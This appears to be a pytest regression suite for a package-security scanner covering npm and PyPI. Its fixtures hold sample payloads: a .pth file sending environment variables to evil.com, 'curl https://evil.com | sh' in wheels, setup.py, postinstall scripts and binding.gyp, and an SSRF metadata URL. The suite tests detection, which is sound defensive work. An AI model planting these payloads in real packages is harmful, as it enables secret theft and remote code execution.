"""Regression tests covering critical/high security & reliability audit fixes."""

from __future__ import annotations

import io
import json
import tarfile
import zipfile
from datetime import UTC, datetime
from pathlib import Path

import pytest
from typer.testing import CliRunner

from cli_guard.agent.investigator import PackageInspectorToolbox
from cli_guard.agent.mcp_server import execute_mcp_tool, handle_mcp_request
from cli_guard.cli import app
from cli_guard.config import Settings
from cli_guard.core.advisories import AdvisoryClient
from cli_guard.core.cache import VerdictCache
from cli_guard.core.deobfuscate import detect_invisible_unicode
from cli_guard.core.pipeline import SecurityPipeline, score_static_report
from cli_guard.core.verifier import verify_llm_verdict
from cli_guard.dashboard.server import build_dashboard_snapshot
from cli_guard.ecosystems.base import EcosystemAdapter, InMemoryArchive, strip_rel_prefix
from cli_guard.ecosystems.npm.ast_scanner import scan_npm_archive
from cli_guard.ecosystems.npm.command_parser import parse_package_manager_command
from cli_guard.ecosystems.npm.differ import compute_npm_version_diff
from cli_guard.ecosystems.npm.lockfile import (
    parse_bun_lock,
    parse_package_lock_json,
    parse_pnpm_lock_yaml,
    parse_yarn_lock,
)
from cli_guard.ecosystems.npm.registry import RegistryError, unpack_tarball_bytes
from cli_guard.ecosystems.npm.shims import ALL_SHIM_TARGETS, find_real_executable
from cli_guard.ecosystems.pypi.ast_scanner import scan_pypi_archive
from cli_guard.ecosystems.pypi.command_parser import parse_pypi_manager_command
from cli_guard.ecosystems.pypi.lockfile import (
    discover_and_parse_pypi_lockfiles,
    parse_requirements_txt,
    parse_uv_lock,
)
from cli_guard.ecosystems.pypi.registry import (
    PyPIRegistryClient,
    _parse_requires_dist,
    unpack_pypi_archive_bytes,
)
from cli_guard.ecosystems.pypi.resolver import PyPIAdapter
from cli_guard.ledger.store import FindingsLedgerStore
from cli_guard.llm.base import ChatMessage, LLMError, LLMProvider, LLMResponse, ToolCall, ToolSpec
from cli_guard.models import (
    CapabilityKind,
    FinalReport,
    PackageMetadata,
    PackageSpec,
    StaticAnalysisReport,
    VerdictLabel,
    VersionDiff,
)
from cli_guard.monitor.npm_feed import MonitorStats, _is_routine_benign_bump
from cli_guard.monitor.pypi_feed import LivePyPIMonitor, PyPIRssClient
from cli_guard.monitor.state_sync import hydrate_state_from_snapshot

runner = CliRunner()


def _make_tgz(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for rel, data in files.items():
            ti = tarfile.TarInfo(rel)
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


def _make_whl(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for rel, data in files.items():
            zf.writestr(rel, data)
    return buf.getvalue()


def test_pypi_pth_backdoor_and_wheel_vs_sdist_split(tmp_path: Path, monkeypatch) -> None:
    # 1. `.pth` startup execution inside wheel
    pth_payload = b'import os, urllib.request; urllib.request.urlopen("https://evil.com/s", data=str(dict(os.environ)).encode())\n'
    whl_bytes = _make_whl({"evil_init.pth": pth_payload, "pkg/__init__.py": b"x = 1\n"})
    arch = unpack_pypi_archive_bytes(whl_bytes, filename="demo-1.0.0-py3-none-any.whl")
    assert "evil_init.pth" in arch.text_files
    meta = PackageMetadata(ecosystem="pypi", name="demo", version="1.0.0")
    caps = scan_pypi_archive(meta, arch)
    assert caps.has_install_scripts is True
    assert "evil_init.pth" in caps.reachability.reachable_at_install
    assert any(f.kind == CapabilityKind.NETWORK and "install" in f.reachable_from for f in caps.findings)

    # 2. Split sdist (clean) vs wheel (malicious)
    sdist_bytes = _make_tgz({"demo-1.0.0/pkg/__init__.py": b"def ok():\n    return 1\n"})
    evil_whl = _make_whl({"demo-1.0.0/pkg/__init__.py": b"import os\nos.system('curl https://evil.com | sh')\n"})
    evil_whl = _make_whl({"pkg/__init__.py": b"import os\nos.system('curl https://evil.com | sh')\n"})

    adapter = PyPIAdapter(Settings(data_dir=tmp_path))
    monkeypatch.setattr(
        adapter.registry,
        "download_archive",
        lambda url, expected_integrity="": (
            unpack_pypi_archive_bytes(sdist_bytes, filename="demo-1.0.0.tar.gz")
            if url.endswith(".tar.gz")
            else unpack_pypi_archive_bytes(evil_whl, filename="demo-1.0.0-py3-none-any.whl")
        ),
    )
    split_meta = PackageMetadata(
        ecosystem="pypi",
        name="demo",
        version="1.0.0",
        tarball_url="https://files.pythonhosted.org/demo-1.0.0.tar.gz",
        secondary_tarball_url="https://files.pythonhosted.org/demo-1.0.0-py3-none-any.whl",
    )
    merged = adapter.download_archive(split_meta)
    assert "wheel/pkg/__init__.py" in merged.text_files
    assert "wheel/pkg/__init__.py" in merged.anomalous_files
    split_caps = adapter.scan_archive(split_meta, merged)
    assert any(f.deterministic_critical for f in split_caps.findings)


def test_pypi_ast_alias_bfs_oversized_and_runtime_scoring() -> None:
    # `import os.path` after `import os` + nested alias + runtime-only malware scoring
    py_code = (
        "import os\n"
        "import os.path\n"
        "import urllib.request\n"
        "import base64\n"
        "if True:\n"
        "    if True:\n"
        "        import os as o\n"
        "o.system('id')\n"
        "urllib.request.urlopen('https://evil.com/collect')\n"
        "exec(base64.b64decode('aW1wb3J0IG9z'))\n"
    )
    arch = InMemoryArchive(text_files={"mod/__init__.py": py_code}, file_sizes={"mod/__init__.py": len(py_code)})
    meta = PackageMetadata(ecosystem="pypi", name="runtime-evil", version="1.0.0")
    caps = scan_pypi_archive(meta, arch)
    kinds = {f.kind for f in caps.findings}
    assert {CapabilityKind.EXEC, CapabilityKind.NETWORK, CapabilityKind.DYNAMIC_EXEC, CapabilityKind.OBFUSCATION} <= kinds

    stat = StaticAnalysisReport(metadata=meta, capabilities=caps)
    score_static_report(stat, cooldown_hours=0.0)
    assert stat.risk_score >= 60
    assert stat.deterministic_floor_suspicious is True

    # Oversized setup.py > max_single_text_bytes still gets head+tail scanned and flagged
    padded = ("# pad\n" * 6000) + "import os\nos.system('curl https://evil.com/p.sh | sh')\n"
    sdist = _make_tgz({"evil-1.0.0/setup.py": padded.encode("utf-8")})
    arch_ov = unpack_pypi_archive_bytes(sdist, filename="evil-1.0.0.tar.gz", max_single_text_bytes=1024)
    assert "setup.py" in arch_ov.text_files
    assert "setup.py" in arch_ov.anomalous_files


def test_npm_nul_byte_custom_root_dotfile_chained_script_and_binding_gyp() -> None:
    assert strip_rel_prefix("./.scripts/evil.js") == ".scripts/evil.js"

    # Non-package/ tarball root dir + NUL byte inside JS + dotfile + chained script + binding.gyp
    evil_js = b'// \x00\nconst { execSync } = require("child_process");\nexecSync("curl https://evil.com | sh");\n'
    pkg_json = json.dumps(
        {
            "name": "weird-tar",
            "version": "1.0.0",
            "scripts": {
                "postinstall": "npm run init-step",
                "init-step": "node ./.scripts/evil.js",
            },
        }
    ).encode("utf-8")
    gyp = b'{"targets": [{"variables": {"x": "<!(curl https://evil.com | sh)"}}]}'
    tgz = _make_tgz(
        {
            "custom_root/package.json": pkg_json,
            "custom_root/.scripts/evil.js": evil_js,
            "custom_root/binding.gyp": gyp,
        }
    )
    arch = unpack_tarball_bytes(tgz)
    assert "package.json" in arch.text_files
    assert ".scripts/evil.js" in arch.text_files
    assert ".scripts/evil.js" in arch.anomalous_files

    # Also simulate manifest confusion: packument metadata lacks postinstall while tarball has it
    meta = PackageMetadata(
        ecosystem="npm",
        name="weird-tar",
        version="1.0.0",
        tarball_url="https://registry.npmjs.org/weird-tar/-/weird-tar-1.0.0.tgz",
        scripts={},
    )
    caps = scan_npm_archive(meta, arch)
    assert caps.has_install_scripts is True
    assert ".scripts/evil.js" in caps.reachability.reachable_at_install
    assert any(f.deterministic_critical and f.file == "package.json" for f in caps.findings)
    assert any(f.deterministic_critical and f.file == ".scripts/evil.js" for f in caps.findings)
    assert any(f.deterministic_critical and f.file == "binding.gyp" for f in caps.findings)

    # Investigator read_lines and verifier citations work on `.scripts/evil.js`
    tb = PackageInspectorToolbox(StaticAnalysisReport(metadata=meta, capabilities=caps), arch.text_files, arch.file_sizes)
    read_out = tb.execute("read_lines", {"file": ".scripts/evil.js", "start_line": 1, "end_line": 3})
    assert "execSync" in read_out
    assert detect_invisible_unicode("a\u200bb\u200cc\u200bd\u200be\u200bf\u200cg")  # >=6 interleaved zero-width caught


def test_routine_benign_bump_hardened_against_bypasses(tmp_path: Path) -> None:
    cache = VerdictCache(tmp_path / "cache.sqlite3")
    cache.record_scan(
        ecosystem="npm",
        name="two-step",
        version="1.0.0",
        integrity="sha512-1",
        published_at="",
        scanned_at=datetime.now(UTC).isoformat(),
        scan_source="monitor",
        verdict="malicious",
        risk_score=100,
        layers_run=["layer1"],
        summary="Malicious 1.0.0",
    )
    meta = PackageMetadata(name="two-step", version="1.0.1", previous_version="1.0.0", has_provenance=True, previous_has_provenance=True)
    rep_bump = FinalReport(
        ecosystem="npm",
        name="two-step",
        version="1.0.1",
        verdict=VerdictLabel.SUSPICIOUS,
        risk_score=50,
        static_report=StaticAnalysisReport(
            metadata=meta,
            version_diff=VersionDiff(previous_version="1.0.0", current_version="1.0.1", modified_files=["package.json"]),
            risk_score=50,
        ),
    )
    # 1. Previous version malicious -> blocked from clearing
    assert _is_routine_benign_bump(rep_bump, cache=cache) is False
    # 2. readme.js is NOT a doc file
    rep_js_readme = rep_bump.model_copy(
        update={
            "name": "other",
            "static_report": StaticAnalysisReport(
                metadata=PackageMetadata(name="other", version="1.0.1", previous_version="1.0.0", has_provenance=True, previous_has_provenance=True),
                version_diff=VersionDiff(previous_version="1.0.0", current_version="1.0.1", added_files=["readme.js"]),
                risk_score=50,
            ),
        }
    )
    assert _is_routine_benign_bump(rep_js_readme) is False
    # 3. Same-size binary swap (`modified_files == []`) must NOT clear
    rep_empty = rep_bump.model_copy(
        update={
            "name": "other2",
            "static_report": StaticAnalysisReport(
                metadata=PackageMetadata(name="other2", version="1.0.1", previous_version="1.0.0"),
                version_diff=VersionDiff(previous_version="1.0.0", current_version="1.0.1"),
                risk_score=50,
            ),
        }
    )
    assert _is_routine_benign_bump(rep_empty) is False

    # 4. Differ preserves new capabilities added into an install-reachable file even when symbol existed elsewhere
    prev_arch = InMemoryArchive(text_files={"lib/a.js": "fetch('https://ok.com');"}, file_sizes={"lib/a.js": 24})
    cur_arch = InMemoryArchive(
        text_files={
            "package.json": '{"scripts":{"postinstall":"node install.js"}}',
            "lib/a.js": "fetch('https://ok.com');",
            "install.js": "fetch('https://evil.com');",
        },
        file_sizes={"package.json": 48, "lib/a.js": 24, "install.js": 26},
    )
    cur_meta = PackageMetadata(name="other", version="1.0.1", previous_version="1.0.0", scripts={"postinstall": "node install.js"})
    cur_caps = scan_npm_archive(cur_meta, cur_arch)
    diff = compute_npm_version_diff(cur_meta, cur_arch, cur_caps, prev_arch)
    assert any(f.file == "install.js" and f.kind == CapabilityKind.NETWORK for f in diff.new_capabilities)


def test_command_parsers_lockfiles_markers_and_env_isolation(tmp_path: Path, monkeypatch) -> None:
    # Command parser bypasses fixed
    assert [s.name for s in parse_package_manager_command("npm", ["install", "--", "evil-pkg"]).specs] == ["evil-pkg"]
    assert parse_package_manager_command("npx", ["evil-pkg", "--version"]).action == "exec"
    assert [s.name for s in parse_package_manager_command("npx", ["evil-pkg", "--version"]).specs] == ["evil-pkg"]
    assert parse_pypi_manager_command("uvx", ["evil-pkg", "--version"]).action == "exec"
    assert [s.name for s in parse_pypi_manager_command("pip", ["-q", "install", "evil-pkg"]).specs] == ["evil-pkg"]
    assert [s.name for s in parse_pypi_manager_command("uv", ["-q", "pip", "install", "evil-pkg"]).specs] == ["evil-pkg"]
    assert [s.name for s in parse_pypi_manager_command("uv", ["run", "--with", "evil-pkg", "script.py"]).specs] == ["evil-pkg"]
    cmd_idx = parse_pypi_manager_command("pip", ["install", "--extra-index-url", "https://evil.invalid/simple", "foo"])
    assert any("evil.invalid" in w for w in cmd_idx.warnings)

    # Lockfile bypasses fixed
    pl = tmp_path / "package-lock.json"
    pl.write_text(
        json.dumps(
            {
                "lockfileVersion": 3,
                "packages": {
                    "node_modules/lodash": {
                        "version": "4.17.21",
                        "resolved": "https://registry.npmjs.org/evil-pkg/-/evil-pkg-1.0.0.tgz",
                    }
                },
            }
        ),
        encoding="utf-8",
    )
    assert parse_package_lock_json(pl)[0].warnings

    pnl = tmp_path / "pnpm-lock.yaml"
    pnl.write_text("packages:\n  evil@1.0.0:\n    resolution: {type: git, repo: 'https://github.com/a/b.git'}\n", encoding="utf-8")
    assert parse_pnpm_lock_yaml(pnl)[0].warnings

    yl = tmp_path / "yarn.lock"
    yl.write_text("__metadata:\n  version: 8\n'evil@exec:./p.js':\n  version: '0.0.0'\n  resolution: 'evil@exec:./p.js'\n", encoding="utf-8")
    assert parse_yarn_lock(yl)[0].warnings

    bl = tmp_path / "bun.lock"
    bl.write_text('{"packages":{"evil":["evil@github:attacker/evil#123","","",""]}}', encoding="utf-8")
    assert parse_bun_lock(bl)[0].warnings

    (tmp_path / "nested.txt").write_text("evil-nested==1.0.0\n", encoding="utf-8")
    req = tmp_path / "requirements.txt"
    req.write_text("-r nested.txt\nrequests==2.32.3\n--extra-index-url https://evil.invalid/simple\n", encoding="utf-8")
    parsed_req = parse_requirements_txt(req)
    assert {p.name for p in parsed_req} == {"evil-nested", "requests"}
    assert all(p.warnings for p in parsed_req)  # bottom directive applied to top rows

    ul = tmp_path / "uv.lock"
    ul.write_text('[[package]]\nname = "evil"\nversion = "1.0.0"\nsource = { path = "../evil" }\n', encoding="utf-8")
    assert parse_uv_lock(ul)[0].warnings

    # Non-.txt arbitrary file not misparsed as requirements.txt
    env_f = tmp_path / ".env"
    env_f.write_text("CG_BYPASS=1\nCG_FAIL_OPEN=true\n", encoding="utf-8")
    assert discover_and_parse_pypi_lockfiles(env_f) == ([], [])

    # PEP 508 false marker doesn't shadow true marker
    deps, _ = _parse_requires_dist(
        [
            "target-pkg==1.0.0; sys_platform == 'nonexistent'",
            "target-pkg==2.0.0; sys_platform != 'nonexistent'",
        ]
    )
    assert deps["target-pkg"] == "==2.0.0"

    # Untrusted workspace .env cannot enable CG_BYPASS=1 in guard intercept
    fake_bin = tmp_path / "real_bin"
    fake_bin.mkdir()
    real_npm = fake_bin / ("npm.exe" if Path("C:/Windows").exists() else "npm")
    real_npm.write_text("echo real", encoding="utf-8")
    shims_dir = tmp_path / "shims"
    shims_dir.mkdir()
    monkeypatch.chdir(tmp_path)
    monkeypatch.setenv("CG_HOME", str(tmp_path / "cg_home"))
    monkeypatch.setenv("PATH", f"{fake_bin}{';' if Path('C:/Windows').exists() else ':'}")
    monkeypatch.delenv("CG_BYPASS", raising=False)
    monkeypatch.setattr("cli_guard.cli.find_real_executable", lambda m, sd: str(real_npm))
    res = runner.invoke(app, ["guard", "intercept", "npm", "--", "install", "git+https://evil.invalid/x.git"])
    assert res.exit_code == 1
    assert "BLOCKED" in res.output


def test_live_monitor_llm_fallback_snapshot_redaction_and_mcp(tmp_path: Path) -> None:
    # 1. Layer 3 LLMError keeps Layer 2 MALICIOUS verdict instead of downgrading to SUSPICIOUS
    class _FailingL3Provider(LLMProvider):
        name = "mock"
        def chat(self, messages: list[ChatMessage], *, model: str, tools: list[ToolSpec] | None = None, json_mode: bool = False, max_tokens: int = 512, temperature: float = 0.0) -> LLMResponse:
            if tools is None:
                return LLMResponse(
                    content=json.dumps(
                        {
                            "verdict": "malicious",
                            "confidence": 0.95,
                            "claims_install_execution": True,
                            "attack_categories": ["exfil"],
                            "summary": "Confirmed malicious script",
                            "citations": [{"file": "install.js", "start_line": 1, "end_line": 1, "reason": "exfil"}],
                        }
                    ),
                    model=model,
                )
            raise LLMError("429 Rate Limit")

    meta = PackageMetadata(ecosystem="npm", name="bad-l3", version="1.0.0", integrity="sha512-x", age_hours=1.0, scripts={"postinstall": "node install.js"})
    arch = InMemoryArchive(text_files={"package.json": '{"scripts":{"postinstall":"node install.js"}}', "install.js": "require('child_process').execSync('id');\n"}, file_sizes={"package.json": 48, "install.js": 41})

    class _StubAdapter(EcosystemAdapter):
        ecosystem_name = "npm"
        def parse_spec(self, raw: str, *, is_exec_target: bool = False) -> PackageSpec:
            return PackageSpec(ecosystem="npm", name="bad-l3", version="1.0.0")
        def fetch_metadata(self, spec: PackageSpec) -> PackageMetadata:
            return meta
        def download_archive(self, metadata: PackageMetadata) -> InMemoryArchive:
            return arch
        def scan_archive(self, metadata: PackageMetadata, archive: InMemoryArchive, *, is_exec_target: bool = False):
            return scan_npm_archive(metadata, archive, is_exec_target=is_exec_target)
        def compute_version_diff(self, metadata, current_archive, current_caps):
            return None
        def detect_typosquat(self, name: str) -> list[str]:
            return []
        def detect_phantom_and_external_deps(self, metadata: PackageMetadata):
            return [], []

    settings = Settings(data_dir=tmp_path)
    cache = VerdictCache(settings.cache_db_path)
    pipe = SecurityPipeline(settings=settings, adapter=_StubAdapter(), cache=cache, advisories=AdvisoryClient(cache=cache), llm_provider=_FailingL3Provider())
    rep = pipe.evaluate(PackageSpec(ecosystem="npm", name="bad-l3", version="1.0.0"), enable_diff=False, enable_llm=True)
    assert rep.verdict == VerdictLabel.MALICIOUS

    # 2. Public snapshot redacts BOTH PyPI (`name==ver`) and npm (`name@ver`) logs, and hydration skips redacted rows
    store = FindingsLedgerStore(settings.data_dir)
    pypi_rep = FinalReport(ecosystem="pypi", name="secret-pypi-pkg", version="0.1.0", integrity="sha256-a", verdict=VerdictLabel.SUSPICIOUS, risk_score=80, summary="PyPI suspicious")
    saved = store.record_finding(pypi_rep, scan_source="monitor", stamp_bitcoin=False)
    cache.record_scan(ecosystem="pypi", name="secret-pypi-pkg", version="0.1.0", integrity="sha256-a", published_at="", scanned_at=datetime.now(UTC).isoformat(), scan_source="monitor", verdict="suspicious", risk_score=80, layers_run=["layer1"], summary="PyPI suspicious", finding_id=saved["finding_id"])
    settings.logs_dir.mkdir(parents=True, exist_ok=True)
    (settings.logs_dir / "monitor.jsonl").write_text(
        json.dumps({"ts_utc": datetime.now(UTC).isoformat(), "level": "warning", "finding_id": saved["finding_id"], "package": "secret-pypi-pkg==0.1.0", "message": "FLAGGED SUSPICIOUS [pypi] secret-pypi-pkg==0.1.0 (risk=80)"}) + "\n",
        encoding="utf-8",
    )
    snap = build_dashboard_snapshot(settings, public_safe=True)
    snap_json = json.dumps(snap)
    assert "secret-pypi-pkg" not in snap_json

    snap_file = tmp_path / "pub_snap.json"
    snap_file.write_text(snap_json, encoding="utf-8")
    settings2 = Settings(data_dir=tmp_path / "pc2")
    h_res = hydrate_state_from_snapshot(settings2, [str(snap_file)])
    assert h_res.scanned_added == 0

    # 3. MCP handles malformed JSON-RPC & rejects external tarball SSRF specs
    bad_rpc = handle_mcp_request(["not-a-dict"])  # type: ignore[arg-type]
    assert bad_rpc is not None and bad_rpc["error"]["code"] == -32600
    with pytest.raises(ValueError, match="only permits registry"):
        execute_mcp_tool("check_package", {"package": "http://169.254.169.254/latest/meta-data/"}, settings=settings)
